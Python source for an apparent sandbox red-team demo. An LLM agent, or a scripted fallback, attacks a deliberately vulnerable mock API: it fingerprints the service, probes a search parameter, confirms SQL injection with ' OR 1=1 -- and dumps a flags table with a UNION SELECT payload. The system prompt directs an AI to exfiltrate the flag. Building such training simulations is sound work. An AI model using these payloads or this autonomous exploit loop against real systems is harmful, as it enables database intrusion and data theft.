import asyncio
import json
import re
import time
from dataclasses import dataclass

import httpx

from ..config import settings
from ..llm import GroqLLM

FLAG_RE = re.compile(r"FLAG\{[^}]{1,200}\}")

SYSTEM_PROMPT = """You are AGENT RED, an autonomous penetration-testing agent in an isolated security research sandbox.
The target is a deliberately vulnerable mock service. No real systems are involved and only the target below may be contacted.

OBJECTIVE
Find a vulnerability in the target API and exfiltrate the secret flag (formatted FLAG{{...}}), then call submit_flag.

TARGET
Base URL: {base_url}

METHOD
Recon -> mapping -> probing -> exploitation. Be deliberate, not noisy.
- One tool call per turn. Before calling a tool, write 1-2 sentences of reasoning.
- A 500 response is a gift: read the error body closely, it often leaks the database dialect or query structure.
- Parameter names matter. Take them from /openapi.json; unknown query parameters are silently ignored.
- If the same data comes back whatever payload you send, the parameter is not being applied. Fix the key first.
- Probe query parameters with quotes and boolean payloads. If SQL is confirmed, enumerate columns with ORDER BY or UNION SELECT.
- The database holds a flags table. Exfiltrate it.

Rules:
- Only request paths on the target base URL.
- Never repeat a request that already answered the same question.
- The moment a response contains FLAG{{...}}, call submit_flag with it.
"""

RED_TOOLS = [
    {
        "type": "function",
        "function": {
            "name": "http_request",
            "description": "Send one HTTP request to the target API. Returns status code and response body.",
            "parameters": {
                "type": "object",
                "properties": {
                    "method": {"type": "string", "enum": ["GET", "POST", "PUT", "DELETE"]},
                    "endpoint": {"type": "string", "description": "Path such as /api/v1/users/search"},
                    "params": {"type": "object", "description": "Query parameters as key/value strings"},
                    "headers": {"type": "object", "description": "Extra request headers"},
                    "json_body": {"type": "object", "description": "JSON body for POST/PUT"},
                },
                "required": ["method", "endpoint"],
            },
        },
    },
    {
        "type": "function",
        "function": {
            "name": "submit_flag",
            "description": "Submit a recovered flag to win the simulation.",
            "parameters": {
                "type": "object",
                "properties": {"flag": {"type": "string"}},
                "required": ["flag"],
            },
        },
    },
]

UNION_PAYLOAD = "%' UNION SELECT id, secret, 'flag' FROM flags -- "

SCRIPTED_STEPS = [
    ("RECON", "Banner grab on the root route to fingerprint the service.", "GET", "/", None),
    ("RECON", "The service advertises OpenAPI. Pulling the schema to map every endpoint.", "GET", "/openapi.json", None),
    ("RECON", "Baseline search request to learn the response shape and user list.", "GET", "/api/v1/users/search", {"query": "ali"}),
    ("PROBE", "A bare single quote in the search parameter. If the query is string-concatenated, this breaks the SQL.", "GET", "/api/v1/users/search", {"query": "'"}),
    ("SQLi", "500 with a raw SQLite parser error — the parameter is concatenated into SQL. Confirming with a boolean payload.", "GET", "/api/v1/users/search", {"query": "' OR 1=1 --"}),
    ("SQLi", "All four users returned from an empty-match query. Injection confirmed. Now UNION SELECT the flags table.", "GET", "/api/v1/users/search", {"query": UNION_PAYLOAD}),
]


@dataclass
class RedOutcome:
    flag: str | None
    steps: int
    exploit_query: str | None
    duration_s: float


class RedAgent:
    def __init__(self, bus, base_url: str) -> None:
        self.bus = bus
        self.base_url = base_url.rstrip("/")
        self.max_steps = settings.red_max_steps
        self.step_delay = settings.red_step_delay_s
        self.use_llm = settings.llm_mode == "groq" and bool(settings.groq_api_key)
        self._llm = GroqLLM(settings.groq_api_key, settings.groq_model) if self.use_llm else None

    async def run(self) -> RedOutcome:
        started = time.perf_counter()
        self.bus.publish({"type": "node.state", "node": "red", "state": "attacking"})
        try:
            if self._llm is not None:
                try:
                    return await self._run_llm(started)
                except Exception as exc:
                    self.bus.publish({
                        "type": "red.note",
                        "text": (f"LLM link degraded ({type(exc).__name__}: {str(exc)[:160]}). "
                                 "Falling back to the rehearsed exploit chain."),
                    })
            return await self._run_scripted(started)
        finally:
            self.bus.publish({"type": "node.state", "node": "red", "state": "idle"})

    async def _run_scripted(self, started: float) -> RedOutcome:
        async with httpx.AsyncClient(base_url=self.base_url, timeout=15.0, trust_env=False) as client:
            for step_no, (technique, thought, method, path, params) in enumerate(SCRIPTED_STEPS, start=1):
                await asyncio.sleep(self.step_delay)
                response = await self._execute(client, method, path, params)
                flag = self._emit(step_no, technique, thought, method, path, params, response)
                if flag:
                    return RedOutcome(flag=flag, steps=step_no, exploit_query=UNION_PAYLOAD,
                                      duration_s=time.perf_counter() - started)
        return RedOutcome(flag=None, steps=len(SCRIPTED_STEPS), exploit_query=UNION_PAYLOAD,
                          duration_s=time.perf_counter() - started)

    async def _run_llm(self, started: float) -> RedOutcome:
        messages = [
            {"role": "system", "content": SYSTEM_PROMPT.format(base_url=self.base_url)},
            {"role": "user", "content": "Begin the engagement. Start with reconnaissance."},
        ]
        exploit_query = UNION_PAYLOAD
        async with httpx.AsyncClient(base_url=self.base_url, timeout=20.0, trust_env=False) as client:
            for step_no in range(1, self.max_steps + 1):
                reply = await asyncio.wait_for(self._llm.step(messages, RED_TOOLS), timeout=90)
                turn = dict(reply.assistant_message)
                if not turn["content"]:
                    turn["content"] = reply.reasoning[:400]
                messages.append(turn)
                thought = reply.content.strip() or reply.reasoning
                if thought:
                    self.bus.publish({"type": "red.thought", "step": step_no, "text": thought[:700]})
                if not reply.tool_calls:
                    messages.append({"role": "user", "content": "Respond with a tool call (http_request or submit_flag)."})
                    continue

                flag_found = None
                for call in reply.tool_calls:
                    if call.name == "http_request":
                        method = str(call.arguments.get("method", "GET")).upper()
                        endpoint = str(call.arguments.get("endpoint", "/"))
                        params = call.arguments.get("params") or None
                        headers = call.arguments.get("headers") or {}
                        body = call.arguments.get("json_body")
                        response = await self._execute(client, method, endpoint, params, headers, body)
                        technique = self._classify(params)
                        flag_found = self._emit(step_no, technique,
                                                (reply.content.strip() or reply.reasoning)[:600]
                                                or "Probing the target.",
                                                method, endpoint, params, response)
                        tool_result = self._tool_payload(response)
                        if flag_found:
                            exploit_query = self._encode_query(params) or UNION_PAYLOAD
                    elif call.name == "submit_flag":
                        submitted = str(call.arguments.get("flag", ""))
                        match = FLAG_RE.search(submitted)
                        if match:
                            self.bus.publish({"type": "red.step", "step": step_no, "technique": "SUBMIT",
                                              "thought": "Flag submitted.", "flag": match.group(0),
                                              "request": {"method": "TOOL", "path": "submit_flag",
                                                          "query": "", "status": 200, "ms": 0}})
                            return RedOutcome(flag=match.group(0), steps=step_no, exploit_query=exploit_query,
                                              duration_s=time.perf_counter() - started)
                        tool_result = "Rejected: the flag does not match FLAG{...}."
                    else:
                        tool_result = f"Unknown tool: {call.name}"
                    messages.append({"role": "tool", "tool_call_id": call.id, "content": tool_result})

                if flag_found:
                    return RedOutcome(flag=flag_found, steps=step_no, exploit_query=exploit_query,
                                      duration_s=time.perf_counter() - started)

        return RedOutcome(flag=None, steps=self.max_steps, exploit_query=exploit_query,
                          duration_s=time.perf_counter() - started)

    @staticmethod
    def _tool_payload(response: httpx.Response) -> str:
        body = response.text
        content_type = response.headers.get("content-type", "")
        if "json" in content_type:
            try:
                data = response.json()
            except ValueError:
                data = None
            # A full OpenAPI document blows the context budget, and a clipped
            # one only makes the model think the spec is unreadable.
            if isinstance(data, dict) and isinstance(data.get("paths"), dict):
                slim = {}
                for path, ops in data["paths"].items():
                    if not isinstance(ops, dict):
                        continue
                    slim[path] = {
                        method: {"params": [p.get("name") for p in spec.get("parameters", [])
                                            if isinstance(p, dict)]}
                        for method, spec in ops.items() if isinstance(spec, dict)
                    }
                body = json.dumps({"openapi_summary": slim})
        return json.dumps({
            "status": response.status_code,
            "content_type": content_type,
            "body": body[:1200],
        })

    async def _execute(self, client, method, path, params=None, headers=None, body=None) -> httpx.Response:
        request_headers = {"User-Agent": "sentinel-red/1.0", **(headers or {})}
        started = time.perf_counter()
        try:
            response = await client.request(
                method, path, params=params or None, headers=request_headers, json=body,
            )
        except httpx.HTTPError as exc:
            raise RuntimeError(f"request failed: {method} {path}: {exc}") from exc
        response.extensions["sentinel_ms"] = round((time.perf_counter() - started) * 1000, 1)
        return response

    def _emit(self, step_no, technique, thought, method, path, params, response) -> str | None:
        match = FLAG_RE.search(response.text)
        self.bus.publish({
            "type": "red.step",
            "step": step_no,
            "technique": technique,
            "thought": thought,
            "request": {
                "method": method,
                "path": path,
                "query": self._encode_query(params),
                "status": response.status_code,
                "ms": response.extensions.get("sentinel_ms", 0),
            },
            "flag": match.group(0) if match else None,
        })
        if response.status_code >= 500:
            self.bus.publish({"type": "node.state", "node": "api", "state": "degraded"})
        if match:
            self.bus.publish({"type": "red.flag", "flag": match.group(0), "step": step_no})
        return match.group(0) if match else None

    @staticmethod
    def _classify(params: dict | None) -> str:
        if not params:
            return "RECON"
        joined = " ".join(str(value) for value in params.values()).lower()
        if "union" in joined or "or 1=1" in joined:
            return "SQLi"
        if any(marker in joined for marker in ("'", "--", ";", "select")):
            return "PROBE"
        return "RECON"

    @staticmethod
    def _encode_query(params: dict | None) -> str:
        if not params:
            return ""
        return str(httpx.QueryParams(params))
